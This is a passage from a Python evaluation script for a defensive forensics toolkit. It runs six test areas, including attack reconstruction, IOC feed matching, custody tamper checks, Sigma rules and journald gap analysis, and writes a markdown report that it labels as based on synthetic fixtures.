    (area / "timeline_gapped.json").write_text(out_gap, encoding="utf-8")
    report_html = area / "timeline_gap_report.html"
    run_cmd(CLI + ["report", str(case_tl), "--format", "html", "--output", str(report_html)])

    clean_j = json.loads(out_clean)
    gap_j = json.loads(out_gap)
    prov_counts: dict[str, int] = {}
    for e in gap_j.get("timeline", []):
        p = str(e.get("timestamp_provenance") or "unknown")
        prov_counts[p] = prov_counts.get(p, 0) + 1

    return {
        "raw_journal_sha256": sha256_file(raw_journal),
        "tampered_journal_sha256": sha256_file(tampered_journal),
        "raw_journal_records": len(parsed),
        "clean_run_rc": rc_clean,
        "clean_run_gaps_count": len(clean_j.get("timeline_gaps", [])),
        "gapped_run_rc": rc_gap,
        "provenance_breakdown": prov_counts,
        "detected_gaps": gap_j.get("timeline_gaps", []),
    }


def render_evaluation_markdown(s: dict[str, Any]) -> str:
    # This runner hand-writes evidence in several areas; the report must say so.
    env = s["environment"]
    a1 = s["area1_attack_reconstruction"]
    a2 = s["area2_ioc_detection"]
    a3 = s["area3_tamper_detection"]
    a4 = s["area4_attack_and_sigma"]
    a5 = s["area5_historical_baselining"]
    a6 = s["area6_forensic_timeline"]

    stage_lines = "\n".join(
        f"- **Stage {st['stage_order']} ({st['tactic']}):** `{st.get('timestamp_utc') or 'observed'}` — {st['title']} ({st['evidence_summary']})"
        for st in a1["stages"]
    )
    tamper_rows = []
    for t in a3["tests"]:
        errs = "; ".join(t["verify_json"].get("custody_errors") or []) or "None"
        tamper_rows.append(
            f"| `{t['test']}` | `{t['tampered_custody_sha256'][:16]}...` | `{t['verify_rc']}` | "
            f"`{t['verify_json'].get('custody_valid')}` | {errs} |"
        )
    run_lines = "\n".join(
        f"- `{r['case_id']}` (`{r['collected_at_utc']}`): **{r['overall_verdict']}** "
        f"({r['overall_risk_score']}/100) — procs={r['processes_count']}, sockets={r['sockets_count']}, "
        f"persistence={r['persistence_count']}, findings={r['findings_count']}"
        for r in a5["trend_report"]["runs"]
    )
    gap_types = {}
    for g in a6["detected_gaps"]:
        gt = g["gap_type"]
        gap_types[gt] = gap_types.get(gt, 0) + 1
    gap_summary = ", ".join(f"`{k}` ({v})" for k, v in sorted(gap_types.items()))
    prov_summary = ", ".join(f"`{k}`: {v}" for k, v in sorted(a6["provenance_breakdown"].items()))
    unsup_lines = ", ".join(f"`{u['file']}` ({u['reason']})" for u in a4["sigma_summary"]["unsupported_list"]) or "None"

    return f"""# End-to-End Evaluation Baseline Report (`toolkit`)

Reproducible validation run covering all six evaluation tracks via [`lab/run_evaluation.py`](../lab/run_evaluation.py).

## Environment & Reproduction

- **Host / Kernel:** `{env['uname']}`
- **Python runtime:** `{env['python']}`
- **Git commit:** `{env['git_head']}`
- **Static collector SHA-256:** `{env['collector_static_sha256']}`

```bash
./install.sh
python3 lab/run_evaluation.py
# Or reuse cached external feeds:
python3 lab/run_evaluation.py --offline
```

## 1. Attack Reconstruction (`ubuntu:24.04` Isolated Container)

- **Bundle SHA-256:** `bundle.tar` `{a1['input_sha256']['bundle.tar']}` | `manifest.json` `{a1['input_sha256']['manifest.json']}`
- **Original VM File SHA-256:** `auth.log` `{a1['input_sha256']['auth.log']}`, `authorized_keys` `{a1['input_sha256']['authorized_keys']}`, `sys-telemetry` `{a1['input_sha256']['cron_sys-telemetry']}`, `telemetry-agent.service` `{a1['input_sha256']['telemetry-agent.service']}`
- **Verdict:** **{a1['overall_verdict']} ({a1['overall_risk_score']}/100)** | Causal links: `{len(a1['causal_links'])}` | ATT&CK IDs: `{len(a1['mitre_techniques'])}`
{stage_lines}

## 2. IOC Extraction, `abuse.ch` / MISP Matching & `ignored_ips`

- **Feed SHA-256:** `feodo_ipblocklist.csv` `{a2['feed_sha256']['feodo_ipblocklist.csv']}`, `misp_event.json` `{a2['feed_sha256']['misp_event.json']}`
- **Extracted IOCs:** `{a2['extracted_iocs_summary']}`
- **Unfiltered Feodo & MISP match (`{a2['tested_live_feodo_ip']}`):** Feodo matched `{len(a2['feodo_match_unfiltered']['matches'])}`, MISP matched `{len(a2['misp_match_unfiltered']['matches'])}`
- **After `ignored_ips` allowlist:** matched `{len(a2['feodo_match_with_ignored_ips']['matches'])}`, muted `{len(a2['feodo_match_with_ignored_ips']['muted_ips'])}`

## 3. Custody Tamper Verification Suite

- **Original `custody.jsonl` SHA-256:** `{a3['original_custody_sha256']}` (`{a3['original_record_count']}` records) | `custody.sig`: `{a3['original_custody_sig_sha256']}`

| Test Case | `custody.jsonl` SHA-256 | Exit | `custody_valid` | Details |
| :--- | :--- | :--- | :--- | :--- |
{chr(10).join(tamper_rows)}

## 4. MITRE ATT&CK STIX & 20 Unmodified Community Sigma Rules

- **Official `enterprise-attack.json` SHA-256:** `{a4['stix_sha256']}` -> `{a4['stix_summary']['techniques_loaded']}` techniques loaded (`{a4['stix_summary']['linux_techniques_count']}` Linux, `{a4['stix_summary']['tactics_count']}` tactics)
- **SigmaHQ 20-rule run (`events` SHA-256 `{a4['events_sha256']}`):** total=`{a4['sigma_summary']['total_rules']}`, evaluated=`{a4['sigma_summary']['supported_loaded']}`, matched_rules=`{a4['sigma_summary'].get('matched_rules_count')}` / `{a4['sigma_summary']['findings_count']}` hits ({', '.join(a4['sigma_summary']['findings_rules'])}), unsupported=`{a4['sigma_summary']['unsupported_count']}` ({unsup_lines})
- **SigmaHQ against collected Ubuntu case (`toolkit sigma run --case ...`):** matched_rules=`{a4['sigma_summary'].get('case_scan_matched_rules_count')}` ({', '.join(a4['sigma_summary'].get('case_scan_findings_rules') or []) or 'None'})

## 5. Longitudinal Host Baselining (`baseline_3runs.db`)

- **SQLite DB SHA-256:** `{a5['sqlite_db_sha256']}` (`{a5['sqlite_row_count']}` rows)
{run_lines}
- **Dirty initial baseline (`baseline_dirty_initial.db`):** `pre_existing_compromise_in_baseline = {a5['dirty_initial_report']['pre_existing_compromise_in_baseline']}` (`{len(a5['dirty_initial_report']['pre_existing_baseline_findings'])}` Run #1 alerts)

## 6. Forensic Timeline, `journald` Provenance & Gap Analysis

- **Raw `journalctl -n 120 -o json` SHA-256:** `{a6['raw_journal_sha256']}` (`{a6['raw_journal_records']}` records)
- **Tampered journal clone SHA-256:** `{a6['tampered_journal_sha256']}`
- **Clean host baseline gaps:** `{a6['clean_run_gaps_count']}`
- **Provenance breakdown (tampered run):** {prov_summary}
- **Detected gaps:** {gap_summary}
"""


def main() -> int:
    ap = argparse.ArgumentParser(description="Run reproducible 6-area evaluation suite")
    ap.add_argument("--work-dir", default="/tmp/toolkit-eval", help="Output folder for generated eval bundles & logs")
    ap.add_argument("--offline", action="store_true", help="Reuse cached downloads instead of network fetch")
    ap.add_argument("--write-docs-report", action="store_true", help="Also refresh docs/evaluation-report.md in repo")
    args = ap.parse_args()

    if not COLLECTOR_BIN.is_file():
        print(f"[!] Missing static collector at {COLLECTOR_BIN}. Run ./install.sh first.", file=sys.stderr)
        return 1

    work = Path(args.work_dir).resolve()
    downloads = work / "_downloads"
    for child in list(work.iterdir()) if work.exists() else []:
        if child.name != "_downloads":
            if child.is_dir():
                shutil.rmtree(child)
            else:
                child.unlink()
    work.mkdir(parents=True, exist_ok=True)
    downloads.mkdir(parents=True, exist_ok=True)

    key_dir = work / "_keys"
    key_dir.mkdir(parents=True, exist_ok=True)
    priv_key = key_dir / "eval_ed25519.key"
    pub_key = key_dir / "eval_ed25519.pub.pem"
    generate_ed25519_keypair(priv_key, pub_key)

    _, uname_out, _ = run_cmd(["uname", "-a"])
    _, git_rev, _ = run_cmd(["git", "rev-parse", "--short", "HEAD"])
    env_info = {
        "uname": uname_out.strip(),
        "python": sys.version.split()[0],
        "git_head": git_rev.strip(),
        "collector_static_sha256": sha256_file(COLLECTOR_BIN),
    }

    print("[1/6] Running Area 1: Isolated Ubuntu 24.04 multi-stage attack reconstruction...")
    a1 = run_area1_attack_reconstruction(work, priv_key, pub_key)
    a1_case = Path(a1["case_dir"])

    print("[2/6] Running Area 2: Live abuse.ch + MISP IOC matching & ignored_ips allowlist...")
    a2 = run_area2_ioc_and_allowlist(work, downloads, a1_case, priv_key, pub_key, args.offline)

    print("[3/6] Running Area 3: Custody tamper suite (tail delete, multi-delete, partial trunc, edit)...")
    a3 = run_area3_tamper_tests(work, a1_case, pub_key)

    print("[4/6] Running Area 4: Official MITRE ATT&CK STIX + 20 unmodified SigmaHQ Linux rules...")
    a4 = run_area4_attack_and_sigma(work, downloads, a1_case, args.offline)

    print("[5/6] Running Area 5: 3-collection host SQLite baselining + dirty initial baseline...")
    a5 = run_area5_historical_baselining(work, priv_key, pub_key)

    print("[6/6] Running Area 6: Raw journalctl -o json ingestion, timestamp provenance & gap analysis...")
    a6 = run_area6_journald_timeline(work, a1_case)

    summary = {
        "environment": env_info,
        "area1_attack_reconstruction": a1,
        "area2_ioc_detection": a2,
        "area3_tamper_detection": a3,
        "area4_attack_and_sigma": a4,
        "area5_historical_baselining": a5,
        "area6_forensic_timeline": a6,
    }
    summary_path = work / "eval_summary.json"
    summary_path.write_text(json.dumps(summary, indent=2), encoding="utf-8")
    md_text = "> **Evidence class: SYNTHETIC FIXTURES** (regression test only, not live-system proof).\n\n" + render_evaluation_markdown(summary)
    report_path = work / "evaluation_report.md"
    report_path.write_text(md_text, encoding="utf-8")
    if args.write_docs_report:
        (REPO_ROOT / "docs" / "evaluation-report.md").write_text(md_text, encoding="utf-8")
    print(f"[+] Evaluation complete. JSON: {summary_path} | Report: {report_path}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
